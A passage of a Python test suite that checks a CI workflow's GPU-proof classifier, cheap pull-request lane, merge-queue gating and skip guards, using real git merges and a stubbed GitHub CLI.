    def test_a_queue_run_without_main_strictly_below_it_never_skips(self) -> None:
        main, group_a, tip = self.stacked_queue()
        self.git("checkout", "-q", "main")
        self.write(CURSOR, '{"v": 6}\n')
        self.commit("main moved elsewhere")
        elsewhere = self.git("rev-parse", "HEAD")
        for name, origin_main in (("no origin/main", None), ("main is the commit itself", tip),
                                  ("main is not below the commit", elsewhere),
                                  ("origin/main is not a commit", "refs/remotes/origin/missing")):
            with self.subTest(case=name):
                if origin_main == "refs/remotes/origin/missing":
                    origin_main = self.git("rev-parse", f"{tip}:{CURSOR}")
                result, output = self.run_step(CLASSIFY_STEP, tip, event="merge_group",
                                               queue_base=group_a, origin_main=origin_main)
                self.assertEqual(output, "", result.stdout + result.stderr)
                guard, _ = self.run_step(self.guard_step, tip, event="merge_group",
                                         queue_base=group_a, origin_main=origin_main)
                self.assertNotEqual(guard.returncode, 0)
        # Control: the same evidence-only commit with main's tip below it skips.
        _, output = self.run_step(CLASSIFY_STEP, tip, event="merge_group", origin_main=group_a)
        self.assertEqual(output, "unaffected=true\n")

    def test_a_main_tip_beside_the_queue_commit_is_no_base(self) -> None:
        # Both commits differ from each other by evidence only, so the
        # classifier alone would allow the skip. main's tip is a sibling of the
        # queue commit, not below it, and that is what refuses.
        main = self.git("rev-parse", "HEAD")
        self.git("checkout", "-q", "-b", "entry", main)
        self.write(CURSOR, '{"v": 7}\n')
        self.commit("evidence entry")
        tip = self.git("rev-parse", "HEAD")
        self.git("checkout", "-q", "-b", "sibling", main)
        self.write(EVENT, "{}\n")
        self.commit("main moved to other evidence")
        sibling = self.git("rev-parse", "HEAD")
        result, output = self.run_step(CLASSIFY_STEP, tip, event="merge_group", origin_main=sibling)
        self.assertEqual(output, "", result.stdout + result.stderr)
        guard, _ = self.run_step(self.guard_step, tip, event="merge_group", origin_main=sibling)
        self.assertNotEqual(guard.returncode, 0)
        # Control: with main's tip below it, the same commit skips.
        _, output = self.run_step(CLASSIFY_STEP, tip, event="merge_group", origin_main=main)
        self.assertEqual(output, "unaffected=true\n")
        guard, _ = self.run_step(self.guard_step, tip, event="merge_group", origin_main=main)
        self.assertEqual(guard.returncode, 0, guard.stdout + guard.stderr)

    def test_no_skip_step_reads_the_merge_group_event_base(self) -> None:
        for name in (CLASSIFY_STEP, self.guard_step):
            header = self.text.split(f"      - name: {name}\n", 1)[1].split("        run: |\n", 1)[0]
            block = header + step_script(self.text, name)
            with self.subTest(step=name):
                self.assertNotIn("base_sha", block)
                self.assertNotIn("QUEUE_BASE", block)
                self.assertIn(QUEUE_MAIN_BASE, step_script(self.text, name))

    def test_moving_sdk_code_into_the_allowlist_needs_the_proof(self) -> None:
        self.git("checkout", "-q", "-b", "topic")
        (self.root / "provenance/pulp-observatory/reports").mkdir(parents=True, exist_ok=True)
        self.git("mv", SDK, "provenance/pulp-observatory/reports/canvas.cpp")
        self.commit("rename")
        self.git("checkout", "-q", "main")
        self.git("merge", "-q", "--no-ff", "-m", "merge", "topic")
        _, output = self.run_step(CLASSIFY_STEP, self.git("rev-parse", "HEAD"))
        self.assertEqual(output, "")

    def test_every_proof_step_waits_for_the_classifier(self) -> None:
        import re
        def steps(job: str):
            body = re.search(rf"^  {job}:\n(.*?)(?=^  [A-Za-z0-9_-]+:\n|\Z)", self.text, re.M | re.S)
            for block in re.split(r"^      - ", body.group(1), flags=re.M)[1:]:
                name = re.match(r"name: (.*)", block).group(1)
                condition = re.search(r"^        if: (.*)$", block, re.M)
                yield name, condition.group(1) if condition else ""
        gpu = list(steps("gpu-macos-arm64"))
        names = [name for name, _ in gpu]
        start = names.index(CLASSIFY_STEP) + 1
        # The canonical view-audio fetch is pinned byte for byte by
        # test_ci_runner_policy.py and reads only a digest-pinned archive; the
        # re-check runs only with a reused proof, which an unaffected run never has.
        # The agreement check only compares decisions; it never proves.
        exempt = {"Fetch and verify the pinned Pulp view-audio archive",
                  "Re-check the external state a reused proof read",
                  "Agree with the early decision"}
        for name, condition in gpu[start:]:
            if name in exempt:
                continue
            self.assertIn("steps.classify.outputs.unaffected", condition, name)
        for name, condition in steps("sterile-consumer"):
            if name == "Report the reused sterile-consumer proof":
                continue
            self.assertIn("needs.gpu-macos-arm64.outputs.unaffected", condition, name)

    def test_the_steps_run_only_where_the_workflow_says(self) -> None:
        self.assertIn(
            f"      - name: {CLASSIFY_STEP}\n        id: classify\n"
            "        if: github.event_name == 'pull_request' || github.event_name == 'merge_group'\n",
            self.text,
        )
        self.assertIn(
            f"      - name: {GUARD_STEP}\n"
            "        if: always() && steps.classify.outputs.unaffected == 'true'\n",
            self.text,
        )
        self.assertIn("unaffected: ${{ steps.classify.outputs.unaffected }}", self.text)

DEPTH_STEP = "Choose the pull-request proof depth"
CHEAP_GUARD_STEP = "Prove the cheap lane was allowed"
MAC_STEP = "Choose whether a pull request needs a Mac"


class CheapLaneStepTests(StepHarness):
    """The depth step and its guard, run against real merge commits with a stubbed `gh`."""

    def run_depth(self, sha: str, labels: str | None = "", mode: str = "", payload: str = "[]",
                  event: str = "pull_request", classifier_flag: bool = True):
        temp = Path(self.directory.name) / "depth"
        temp.mkdir(exist_ok=True)
        output = temp / "github_output"
        output.write_text("")
        bin_dir = temp / "bin"
        bin_dir.mkdir(exist_ok=True)
        gh = bin_dir / "gh"
        # labels None: the API is unreachable and the payload's labels are read.
        gh.write_text("#!/bin/sh\n" + ("exit 1\n" if labels is None else f"printf '%s' '{labels}'\n"))
        gh.chmod(0o755)
        result = subprocess.run(
            ["bash", "-e", "-c", step_script(self.text, DEPTH_STEP)],
            cwd=self.root, capture_output=True, text=True,
            env=dict(os.environ, GITHUB_SHA=sha, GITHUB_OUTPUT=str(output), GITHUB_EVENT_NAME=event,
                     GITHUB_REPOSITORY="o/r", RUNNER_TEMP=str(temp), PR_NUMBER="7", GH_TOKEN="x",
                     PAYLOAD_LABELS=payload, PROOF_MODE=mode, PR_GATING=self.gating,
                     PATH=f"{bin_dir}:{os.environ['PATH']}"),
        )
        return result, output.read_text()

    def test_a_pull_request_the_classifier_clears_takes_the_cheap_lane(self) -> None:
        sha = self.merge({"docs/note.md": "x\n"})
        result, output = self.run_depth(sha)
        self.assertEqual(output, "cheap=true\n", result.stdout + result.stderr)
        guard, _ = self.run_step(CHEAP_GUARD_STEP, sha)
        self.assertEqual(guard.returncode, 0, guard.stderr)

    def test_each_reason_for_the_early_full_proof_is_honoured(self) -> None:
        docs = self.merge({"docs/note.md": "x\n"})
        for name, kwargs in (
            ("the rollback variable", {"mode": "full"}),
            ("the gpu-proof label", {"labels": "bug\ngpu-proof\n"}),
            ("the gpu-proof label from the event payload", {"labels": None, "payload": '["gpu-proof"]'}),
            ("an unreadable label list", {"labels": None, "payload": "not json"}),
        ):
            with self.subTest(reason=name):
                result, output = self.run_depth(docs, **kwargs)
                self.assertEqual(output, "", result.stdout + result.stderr)
                self.assertIn("Running the full GPU proof now", result.stdout)
        other = self.run_depth(docs, labels="bug\nsuperseded\n")[1]
        self.assertEqual(other, "cheap=true\n")
        fallback = self.run_depth(docs, labels=None, payload='["bug"]')[1]
        self.assertEqual(fallback, "cheap=true\n")

    def test_a_gpu_relevant_change_runs_the_early_full_proof(self) -> None:
        sha = self.merge({SDK: "int changed;\n"})
        result, output = self.run_depth(sha)
        self.assertEqual(output, "", result.stdout + result.stderr)
        self.assertIn("the base's classifier says: early", result.stdout)

    def test_a_base_without_the_flag_runs_the_early_full_proof(self) -> None:
        # A base from before the flag rejects it with exit 2.
        self.write("scripts/classify_gpu_proof.py", "import sys\nprint('usage', file=sys.stderr)\nsys.exit(2)\n")
        self.commit("old classifier")
        sha = self.merge({"docs/note.md": "x\n"})
        result, output = self.run_depth(sha)
        self.assertEqual(output, "", result.stdout + result.stderr)
        self.assertIn("unavailable", result.stdout)

    def test_output_from_a_failed_classifier_never_skips_the_proof(self) -> None:
        # A base classifier that prints the skip verdict and then fails: the
        # step must ignore what it printed and run the proof. The decide job's
        # copy of this step is byte-identical (test_ci_runner_policy.py).
        self.write("scripts/classify_gpu_proof.py",
                   "import sys\nprint('not-required')\nsys.exit(1)\n")
        self.commit("failing classifier")
        sha = self.merge({CURSOR: '{"v": 4}\n'})
        result, output = self.run_step(CLASSIFY_STEP, sha)
        self.assertEqual(output, "", result.stdout + result.stderr)
        self.assertIn("unavailable", result.stdout)

    def test_output_from_a_failed_classifier_runs_the_early_full_proof(self) -> None:
        self.write("scripts/classify_gpu_proof.py", "import sys\nprint('cheap')\nsys.exit(1)\n")
        self.commit("failing classifier")
        sha = self.merge({"docs/note.md": "x\n"})
        result, output = self.run_depth(sha)
        self.assertEqual(output, "", result.stdout + result.stderr)
        self.assertIn("unavailable", result.stdout)

    def test_a_new_non_gpu_test_runs_the_cheap_lane(self) -> None:
        # A new non-GPU framework test is built and covered by pr-fast. The
        # merge group still runs the full proof after the cheap lane has built
        # it, even when the change also updates the class manifest.
        name = "vellum.framework.brand-new"
        valid = json.dumps({"schema": "vellum.ctest-classes.v1",
                            "classes": {"pr-fast": ["vellum.a", name], "gpu": [], "slow": []}})
        duplicate = ('{"schema": "vellum.ctest-classes.v1", "classes": {"pr-fast": ["vellum.a"], '
                     '"gpu": [], "slow": [], "pr-fast": ["vellum.a", "%s"]}}' % name)
        base = self.git("rev-parse", "HEAD")
        for label, manifest in (("valid", valid), ("duplicate keys", duplicate)):
            with self.subTest(manifest=label):
                subprocess.run(["git", "-C", str(self.root), "branch", "-q", "-D", "topic"],
                               capture_output=True)
                self.git("checkout", "-q", "-B", "main", base)
                sha = self.merge({"tools/framework-tests/brand_new_test.cpp": "int t() { return 0; }\n",
                                  "scripts/ctest_classes.json": manifest})
                result, output = self.run_depth(sha)
                self.assertEqual(output, "cheap=true\n", result.stdout + result.stderr)
                self.assertIn("Running the cheap lane", result.stdout)
                guard, _ = self.run_step(CHEAP_GUARD_STEP, sha)
                self.assertEqual(guard.returncode, 0, guard.stdout + guard.stderr)

    def test_a_base_without_a_class_manifest_runs_the_early_full_proof(self) -> None:
        # The rule ships before its data: until a manifest exists on the base
        # every pull request, the one that adds the manifest included, runs the
        # full proof as before.
        self.git("rm", "-q", "scripts/ctest_classes.json")
        self.commit("no manifest")
        sha = self.merge({"docs/note.md": "x\n"})
        result, output = self.run_depth(sha)
        self.assertEqual(output, "", result.stdout + result.stderr)
        self.assertIn("the base's classifier says: early", result.stdout)
        guard, _ = self.run_step(CHEAP_GUARD_STEP, sha)
        self.assertNotEqual(guard.returncode, 0)

    def test_the_pull_request_that_adds_the_manifest_runs_the_full_proof(self) -> None:
        self.git("rm", "-q", "scripts/ctest_classes.json")
        self.commit("no manifest")
        sha = self.merge({"scripts/ctest_classes.json": CLASSES})
        result, output = self.run_depth(sha)
        self.assertEqual(output, "", result.stdout + result.stderr)

    def test_a_change_to_the_classifier_never_takes_the_cheap_lane(self) -> None:
        sha = self.merge({"scripts/classify_gpu_proof.py": SCRIPT.read_text() + "\n# edit\n"})
        self.assertEqual(self.run_depth(sha)[1], "")

    def test_a_malformed_path_list_never_answers_cheap_or_not_required(self) -> None:
        listing = Path(self.directory.name) / "paths"
        for data in (b"docs/a.md", b"docs/a.md\0\0docs/b.md\0", b"docs//a.md\0", b"./docs/a.md\0",
                     b"docs/./a.md\0", b"docs/a/\0", b"docs/../a.md\0", b"/docs/a.md\0", b"\xff\0",
                     b"provenance/pulp-observatory/cursor.json"):
            with self.subTest(data=data):
                listing.write_bytes(data)
                for mode, answer in (("--early-proof", "early\n"), (None, "required\n")):
                    args = ["python3", "-I", str(SCRIPT), "--classes-file",
                            str(self.root / "scripts/ctest_classes.json"), "--files0-from", str(listing)]
                    if mode:
                        args.insert(3, mode)
                    self.assertEqual(subprocess.run(args, capture_output=True, text=True).stdout, answer)
        # Controls: the same paths, well formed, are cheap and not required.
        listing.write_bytes(b"docs/a.md\0")
        early = ["python3", "-I", str(SCRIPT), "--early-proof", "--classes-file",
                 str(self.root / "scripts/ctest_classes.json"), "--files0-from", str(listing)]
        self.assertEqual(subprocess.run(early, capture_output=True, text=True).stdout, "cheap\n")
        listing.write_bytes(CURSOR.encode() + b"\0")
        plain = ["python3", "-I", str(SCRIPT), "--files0-from", str(listing)]
        self.assertEqual(subprocess.run(plain, capture_output=True, text=True).stdout, "not-required\n")

    def test_the_guard_refuses_the_cheap_lane_outside_a_pull_request_or_for_a_gpu_change(self) -> None:
        docs = self.merge({"docs/note.md": "x\n"})
        for event in ("merge_group", "push", "workflow_dispatch"):
            with self.subTest(event=event):
                guard, _ = self.run_step(CHEAP_GUARD_STEP, docs, event=event)
                self.assertNotEqual(guard.returncode, 0)
                self.assertIn("may not take the cheap lane", guard.stdout)
        gpu = self.merge_again({SDK: "int w;\n"})
        guard, _ = self.run_step(CHEAP_GUARD_STEP, gpu)
        self.assertNotEqual(guard.returncode, 0)
        self.assertIn("the base's classifier says: early", guard.stdout)


# A value that is not exactly `merge-queue` must leave every test above as it
# is: each subclass reruns the whole suite with that value set.
class StrayGatingEmptyTests(CheapLaneStepTests):
    gating = " "


class StrayGatingCaseTests(CheapLaneStepTests):
    gating = "Merge-Queue"


class StrayGatingUnderscoreTests(CheapLaneStepTests):
    gating = "merge_queue"


class StrayGatingPaddedTests(CheapLaneStepTests):
    gating = "merge-queue "


class StrayGatingTrueTests(CheapLaneStepTests):
    gating = "true"


class MergeQueueGatingTests(StepHarness):
    """VELLUM_GPU_PR_GATING=merge-queue: every pull request is cheap, nothing else is."""

    gating = "merge-queue"
    run_depth = CheapLaneStepTests.run_depth

    def test_every_pull_request_takes_the_cheap_lane_and_the_guard_agrees(self) -> None:
        for name, changes, kwargs in (
            ("a GPU source", {SDK: "int changed;\n"}, {}),
            ("the classifier", {"scripts/classify_gpu_proof.py": SCRIPT.read_text() + "\n# edit\n"}, {}),
            ("the gpu-proof label", {"docs/note.md": "x\n"}, {"labels": "gpu-proof\n"}),
            ("an unreadable label list", {"docs/note.md": "y\n"}, {"labels": None, "payload": "x"}),
        ):
            with self.subTest(change=name):
                subprocess.run(["git", "-C", str(self.root), "branch", "-q", "-D", "topic"],
                               capture_output=True)
                sha = self.merge(changes)
                result, output = self.run_depth(sha, **kwargs)
                self.assertEqual(output, "cheap=true\nqueue_mode=true\n", result.stdout + result.stderr)
                guard, _ = self.run_step(CHEAP_GUARD_STEP, sha)
                self.assertEqual(guard.returncode, 0, guard.stdout + guard.stderr)
                # Negative control: unset, the same GPU change takes the full proof.
                if name == "a GPU source":
                    self.gating = ""
                    try:
                        self.assertEqual(self.run_depth(sha)[1], "")
                        self.assertNotEqual(self.run_step(CHEAP_GUARD_STEP, sha)[0].returncode, 0)
                    finally:
                        self.gating = "merge-queue"

    def test_the_owner_rollback_still_runs_the_full_proof(self) -> None:
        sha = self.merge({"docs/note.md": "x\n"})
        result, output = self.run_depth(sha, mode="full")
        self.assertEqual(output, "", result.stdout + result.stderr)
        self.assertIn("VELLUM_PR_GPU_PROOF=full", result.stdout)

    def test_the_merge_group_and_every_other_event_never_take_the_cheap_lane(self) -> None:
        sha = self.merge({"docs/note.md": "x\n"})
        for event in ("merge_group", "push", "workflow_dispatch", "schedule"):
            with self.subTest(event=event):
                guard, _ = self.run_step(CHEAP_GUARD_STEP, sha, event=event)
                self.assertNotEqual(guard.returncode, 0)
                self.assertIn("may not take the cheap lane", guard.stdout)
        # Negative control: the same commit as a pull request passes the guard.
        self.assertEqual(self.run_step(CHEAP_GUARD_STEP, sha)[0].returncode, 0)


class NoMacStepTests(StepHarness):
    """The step that lets a cheap pull request finish without a Mac, and its guard."""

    ON = {"MAC_SKIP": "on", "PR_GATING": "merge-queue", "PROOF_MODE": ""}

    def run_with(self, name: str, sha: str, event: str = "pull_request", **variables: str):
        """run_step with the step's own variables, which the harness does not set."""
        saved = {key: os.environ.get(key) for key in (*self.ON, "NO_MAC")}
        self.gating = variables.get("PR_GATING", "")
        os.environ.update({key: variables.get(key, "") for key in saved})
        try:
            return self.run_step(name, sha, event=event)
        finally:
            for key, value in saved.items():
                if value is None:
                    os.environ.pop(key, None)
                else:
                    os.environ[key] = value

    def test_a_listed_change_needs_no_mac_and_the_guard_agrees(self) -> None:
        sha = self.merge({"docs/note.md": "x\n"})
        result, output = self.run_with(MAC_STEP, sha, **self.ON)
        self.assertEqual(output, "skip=true\n", result.stdout + result.stderr)
        guard, _ = self.run_with(CHEAP_GUARD_STEP, sha, NO_MAC="true", **self.ON)
        self.assertEqual(guard.returncode, 0, guard.stdout + guard.stderr)

    def test_any_other_change_takes_the_mac_and_the_guard_refuses_a_skip(self) -> None:
        sha = self.merge({"docs/note.md": "x\n", SDK: "int changed;\n"})
        self.assertEqual(self.run_with(MAC_STEP, sha, **self.ON)[1], "")
        guard, _ = self.run_with(CHEAP_GUARD_STEP, sha, NO_MAC="true", **self.ON)
        self.assertNotEqual(guard.returncode, 0)
        self.assertIn("the base's classifier says: mac", guard.stdout)
        # Control: the same commit passes the guard when the Mac did run.
        self.assertEqual(self.run_with(CHEAP_GUARD_STEP, sha, **self.ON)[0].returncode, 0)

    def test_only_the_exact_variables_allow_it(self) -> None:
        sha = self.merge({"docs/note.md": "x\n"})
        for change in ({"MAC_SKIP": ""}, {"MAC_SKIP": "On"}, {"MAC_SKIP": "true"}, {"MAC_SKIP": " on"},
                       {"PROOF_MODE": "full"}, {"PR_GATING": ""}, {"PR_GATING": "Merge-Queue"}):
            with self.subTest(**change):
                self.assertEqual(self.run_with(MAC_STEP, sha, **{**self.ON, **change})[1], "")
                guard, _ = self.run_with(CHEAP_GUARD_STEP, sha, NO_MAC="true", **{**self.ON, **change})
                self.assertNotEqual(guard.returncode, 0)

    def test_the_base_judges_a_change_that_widens_the_list(self) -> None:
        widened = SCRIPT.read_text().replace("NO_MAC = (\n", 'NO_MAC = (\n    re.compile(r".*"),\n', 1)
        self.assertNotEqual(widened, SCRIPT.read_text())
        sha = self.merge({"scripts/classify_gpu_proof.py": widened, SDK: "int changed;\n"})
        self.assertEqual(self.run_with(MAC_STEP, sha, **self.ON)[1], "")

    def test_a_base_without_the_flag_or_a_failing_one_takes_the_mac(self) -> None:
        for text in ("import sys\nprint('no-mac')\nsys.exit(2)\n", "print('no mac')\n"):
            with self.subTest(classifier=text):
                self.write("scripts/classify_gpu_proof.py", text)
                self.commit("base classifier")
                subprocess.run(["git", "-C", str(self.root), "branch", "-q", "-D", "topic"], capture_output=True)
                sha = self.merge({"docs/note.md": text})
                self.assertEqual(self.run_with(MAC_STEP, sha, **self.ON)[1], "")
        self.git("rm", "-q", "scripts/classify_gpu_proof.py")
        self.commit("no classifier")
        self.assertEqual(self.run_with(MAC_STEP, self.merge_again({"docs/note.md": "y\n"}), **self.ON)[1], "")

    def test_a_rename_a_mode_change_and_a_submodule_are_judged_by_every_path(self) -> None:
        self.write("scripts/tool.py", "print(1)\n" * 20)
        self.write("docs/guide.md", "text\n" * 20)
        self.commit("files")

        def merged(*commands: list[str]) -> str:
            subprocess.run(["git", "-C", str(self.root), "branch", "-q", "-D", "topic"], capture_output=True)
            self.git("checkout", "-q", "-b", "topic")
            for command in commands:
                self.git(*command)
            self.git("commit", "-q", "-m", "topic")
            # Leave the topic clean before main is checked out again.
            self.git("reset", "-q", "--hard")
            self.git("checkout", "-q", "main")
            self.git("merge", "-q", "--no-ff", "-m", "merge", "topic")
            return self.git("rev-parse", "HEAD")

        head = self.git("rev-parse", "HEAD")
        link = ["update-index", "--add", "--cacheinfo", f"160000,{head},"]
        cases = {
            "off the list, onto it": (["mv", "scripts/tool.py", "docs/tool.py"],),
            "on the list, off it": (["mv", "docs/guide.md", "graphics/guide.md"],),
            "a mode change off the list": (["update-index", "--chmod=+x", SDK],),
            "a submodule off the list": ([*link[:-1], link[-1] + "vendor/lib"],),
            "a submodule on the list, with its .gitmodules": (
                [*link[:-1], link[-1] + "docs/lib"],
                ["config", "-f", ".gitmodules", "submodule.docs/lib.path", "docs/lib"], ["add", ".gitmodules"]),
        }
        for name, commands in cases.items():
            with self.subTest(name):
                self.git("reset", "-q", "--hard", head)
                (self.root / "graphics").mkdir(exist_ok=True)
                sha = merged(*commands)
                result, output = self.run_with(MAC_STEP, sha, **self.ON)
                self.assertEqual(output, "", result.stdout)
                self.assertIn("classifier verdict: mac", result.stdout)
        # Control: the same harness clears a rename inside the list.
        self.git("reset", "-q", "--hard", head)
        sha = merged(["mv", "docs/guide.md", "docs/renamed.md"])
        self.assertEqual(self.run_with(MAC_STEP, sha, **self.ON)[1], "skip=true\n")

    def test_no_other_event_may_go_without_the_mac(self) -> None:
        self.assertIn(f"      - name: {MAC_STEP}\n        id: mac\n"
                      "        if: github.event_name == 'pull_request' && "
                      "steps.classify.outputs.unaffected != 'true'\n", self.text)
        sha = self.merge({"docs/note.md": "x\n"})
        for event in ("merge_group", "push", "workflow_dispatch", "schedule"):
            guard, _ = self.run_with(CHEAP_GUARD_STEP, sha, event=event, NO_MAC="true", **self.ON)
            self.assertNotEqual(guard.returncode, 0, event)


try:
    import yaml
except ImportError:  # the isolated lane has no PyYAML; the text-level wiring tests still run
    yaml = None


@unittest.skipIf(yaml is None, "PyYAML is not installed")
class CheapLaneWorkflowTests(unittest.TestCase):
    def setUp(self) -> None:
        self.workflow = yaml.safe_load(WORKFLOW.read_text(encoding="utf-8"))
        self.text = WORKFLOW.read_text(encoding="utf-8")
        self.steps = {step["name"]: step for step in self.workflow["jobs"]["gpu-macos-arm64"]["steps"]}

    def test_the_required_contexts_keep_their_names(self) -> None:
        self.assertEqual(sorted(self.workflow["jobs"]),
                         ["cancel-destroyed-groups", "decide", "gpu-input-key-lookup",
                          "gpu-macos-arm64", "gpu-package-offslot", "sdk-intel-release",
                          "sterile-consumer"])
        for job in ("gpu-macos-arm64", "sterile-consumer"):
            self.assertEqual(self.workflow["jobs"][job]["name"], job)

    def test_the_depth_step_runs_only_on_pull_requests(self) -> None:
        condition = self.steps[DEPTH_STEP]["if"]
        self.assertIn("github.event_name == 'pull_request'", condition)
        self.assertNotIn("merge_group", condition)
        self.assertEqual(self.steps[DEPTH_STEP]["id"], "depth")

    def test_the_merge_queue_mode_is_read_from_the_repository_variable_in_bash(self) -> None:
        # Expression `==` ignores case, so the exact match lives in the scripts.
        for name in (DEPTH_STEP, CHEAP_GUARD_STEP):
            with self.subTest(step=name):
                self.assertEqual(self.steps[name]["env"]["PR_GATING"], "${{ vars.VELLUM_GPU_PR_GATING }}")
                self.assertNotIn("GATING", self.steps[name]["if"])
        self.assertNotIn("vars.VELLUM_GPU_PR_GATING ==", self.text)

    # The steps the cheap lane runs; every other proof step must skip when it is chosen.
    CHEAP_KEEPS = {
        CLASSIFY_STEP, MAC_STEP, DEPTH_STEP, "Derive the release identity from CMakeLists.txt",
        "Check changed tests that read a clock",
        "Check out full preserved Vellum history without credentials",
        "Reuse an identical-tree proof", "Re-check the external state a reused proof read",
        "Agree with the early decision", "Refuse to build off a Mac",
        "Size builds to this runner", "Download and verify the locked Skia and Dawn archive",
        "Set up the authoring toolchain", "Start the exact release source contract",
        "Verify the exact release source contract",
        "Build the installed TypeScript and JSX Phase 3 fixture",
        "Fetch and verify the pinned Pulp view-audio archive",
        "Build the cheap pull-request slice", "Run the pr-fast tests", CHEAP_GUARD_STEP,
        "Prove a skipped proof was allowed", "Record the classifier-skip equivalence receipt",
        "Upload the classifier-skip equivalence receipt",
        # Run before checkout, only under VELLUM_STERILE_CONSUMER_MODE; they
        # record the starting environment and the mode and prove nothing.
        "Record the starting environment for the in-VM sterile journey",
        "Choose where the sterile-consumer journey runs",
        # Gated on merge_group alone, so it never runs in the cheap pull-request lane.
        "Stop a proof whose merge group no longer exists",
    }

    def test_every_other_proof_step_skips_in_the_cheap_lane(self) -> None:
        for name, step in self.steps.items():
            if name in self.CHEAP_KEEPS:
                continue
            with self.subTest(step=name):
                self.assertIn("steps.depth.outputs.cheap != 'true'", step.get("if", ""))

    def test_the_cheap_lane_runs_the_labelled_tests_and_leaves_no_reusable_receipt(self) -> None:
        self.assertIn("ctest --test-dir build-cheap -L pr-fast", self.steps["Run the pr-fast tests"]["run"])
        self.assertIn("-DVELLUM_REQUIRE_GPU=ON", self.steps["Build the cheap pull-request slice"]["run"])
        # select_reusable_gpu_proof.py needs this receipt; a cheap run must never write it.
        for name in ("Record the tree this pull-request proof covered", "Upload the proven-tree receipt"):
            self.assertIn("steps.depth.outputs.cheap != 'true'", self.steps[name]["if"])

    def test_the_verified_release_source_step_stays_in_the_cheap_lane(self) -> None:
        # The contract starts early in both lanes; each lane joins it in its own
        # step (the name repeats), so a lane never ends without the verdict.
        start = self.steps["Start the exact release source contract"]
        self.assertNotIn("depth", start["if"])
        self.assertIn("--lane release-source", start["run"])
        joins = [step for step in self.workflow["jobs"]["gpu-macos-arm64"]["steps"]
                 if step["name"] == "Verify the exact release source contract"]
        self.assertEqual(sorted(("depth.outputs.cheap == 'true'" in j["if"]) for j in joins), [False, True])
        for join in joins:
            self.assertIn("background_lane.sh join release-source", join["run"])

    def test_sterile_consumer_only_reports_a_cheap_run(self) -> None:
        job = self.workflow["jobs"]["sterile-consumer"]
        self.assertIn("outputs.cheap == 'true'", job["runs-on"])
        for step in job["steps"]:
            condition = step.get("if", "")
            if step["name"].startswith(("Report", "Install the pinned", "Export", "Download", "Record",
                                        "Verify", "Demonstrate", "Run the complete", "Retain")):
                if step["name"] in ("Report the cheap pull-request lane",):
                    self.assertIn("outputs.cheap == 'true'", condition)
                elif "reused" not in step["name"] and "does not cover" not in step["name"]:
                    self.assertIn("outputs.cheap != 'true'", condition, step["name"])


class ForbiddenDepsStepTests(WorkflowStepTests):
    """An evidence-only change skips forbidden-deps by the same classifier, and only then."""

    workflow = ROOT / ".github" / "workflows" / "provenance.yml"
    guard_step = SKIP_GUARD_STEP
    # The GPU workflow's own step layout; the static tests below cover these jobs.
    test_every_proof_step_waits_for_the_classifier = None
    test_the_steps_run_only_where_the_workflow_says = None


class CleanReleaseStepTests(WorkflowStepTests):
    """The README clean-release job skips on evidence only, by the same classifier."""

    workflow = ROOT / ".github" / "workflows" / "readme-quick-start.yml"
    guard_step = SKIP_GUARD_STEP
    # The GPU workflow's own step layout; the static tests below cover these jobs.
    test_every_proof_step_waits_for_the_classifier = None
    test_the_steps_run_only_where_the_workflow_says = None


class StripTrailingCommentBlockTests(unittest.TestCase):
    OLD = r"\n\n(?:      #.*\n?)+\s*$"

    def test_strips_comment_block(self):
        self.assertEqual(
            strip_trailing_comment_block("  - a: 1\n\n      # x\n      # y\n"),
            "  - a: 1\n",
        )

    def test_keeps_step_without_comment_block(self):
        self.assertEqual(strip_trailing_comment_block("  - a: 1\n"), "  - a: 1\n")
        self.assertEqual(
            strip_trailing_comment_block("  - a: 1\n      # x\n"), "  - a: 1\n      # x\n"
        )

    def test_long_repeated_comment_runs_are_linear(self):
        # Hostile input: one long line of repeated comment markers, then a
        # non-matching tail. The old regex took exponential time on this.
        hostile = "a\n\n" + "      #" * 40 + "\nX"
        start = time.monotonic()
        self.assertEqual(strip_trailing_comment_block(hostile), hostile)
        self.assertLess(time.monotonic() - start, 1.0)


class SkippingJobsStillReportTests(unittest.TestCase):
    """A skipped job must finish green, so no job is skipped as a whole and every step is gated."""

    GATE = "steps.classify.outputs.unaffected != 'true'"
    # The one ungated step allowed besides the classifier and its guard:
    # forbidden-deps' merge-queue reuse, which runs only on a push to main and
    # whose only effect is the run ID it writes to GITHUB_OUTPUT. Bound to its
    # job, name, id, condition and command, so an ordinary step made push-only
    # (and so dropped from pull requests and the queue) is still refused.
    REUSE_JOB = ("provenance.yml", "forbidden-deps")
    REUSE_STEP = ("Reuse the merge-queue run of this exact commit", "reuse",
                  "github.event_name == 'push' && github.ref == 'refs/heads/main'")

    REUSE_STEP_TEXT = (
        '      - name: Reuse the merge-queue run of this exact commit\n'
        '        id: reuse\n'
        "        if: github.event_name == 'push' && github.ref == 'refs/heads/main'\n"
        '        env:\n'
        '          GH_TOKEN: ${{ github.token }}\n'
        '          PUSH_BEFORE: ${{ github.event.before }}\n'
        '        run: |\n'
        '          set -uo pipefail\n'
        '          if run_id="$(python3 -I scripts/select_merge_group_run.py \\\n'
        '              --repository "$GITHUB_REPOSITORY" --sha "$GITHUB_SHA" \\\n'
        '              --workflow provenance.yml --job forbidden-deps \\\n'
        '              --before "$PUSH_BEFORE" --live-path provenance/framework/platforms \\\n'
        '              --step "Resolve landed mirror export receipts" \\\n'
        '              --step "Check out Pulp main with full history for mirror identity" \\\n'
        '              --step "Pin mirror Pulp reads to committed Decision 0010 evidence" \\\n'
        '              --step "Test active-source quarantine and forbidden dependencies" \\\n'
        '              --step "Verify active-source quarantine and forbidden dependencies" \\\n'
        '              --step "Retain forbidden-dependency evidence" \\\n'
        '              --summary "${GITHUB_STEP_SUMMARY:-/dev/null}")" && [[ "$run_id" =~ ^[1-9][0-9]*$ ]]; then\n'
        '            echo "::notice::forbidden-deps passed on this commit in merge-queue run $GITHUB_SERVER_URL/$GITHUB_REPOSITORY/actions/runs/$run_id"\n'
        '            echo "run_id=$run_id" >> "$GITHUB_OUTPUT"\n'
        '          else\n'
        '            echo "::notice::no reusable merge-queue run; running forbidden-deps in full"\n'
        '          fi\n'
    )

    def is_reuse_step(self, workflow: str, job: str, step: str) -> bool:
        # The step must equal the pinned step in every key, and `run` in full,
        # blank lines included: a command after a blank line, an extra key or
        # trailing content all differ. Without PyYAML (the isolated lane) the
        # whole step text, less only the comment block that follows it, must
        # equal the pinned text.
        if (workflow, job) != self.REUSE_JOB:
            return False
        if yaml is None:
            whole = strip_trailing_comment_block(step)
            return whole.rstrip("\n") == self.REUSE_STEP_TEXT.rstrip("\n")
        try:
            return yaml.safe_load(step) == yaml.safe_load(self.REUSE_STEP_TEXT)
        except yaml.YAMLError:
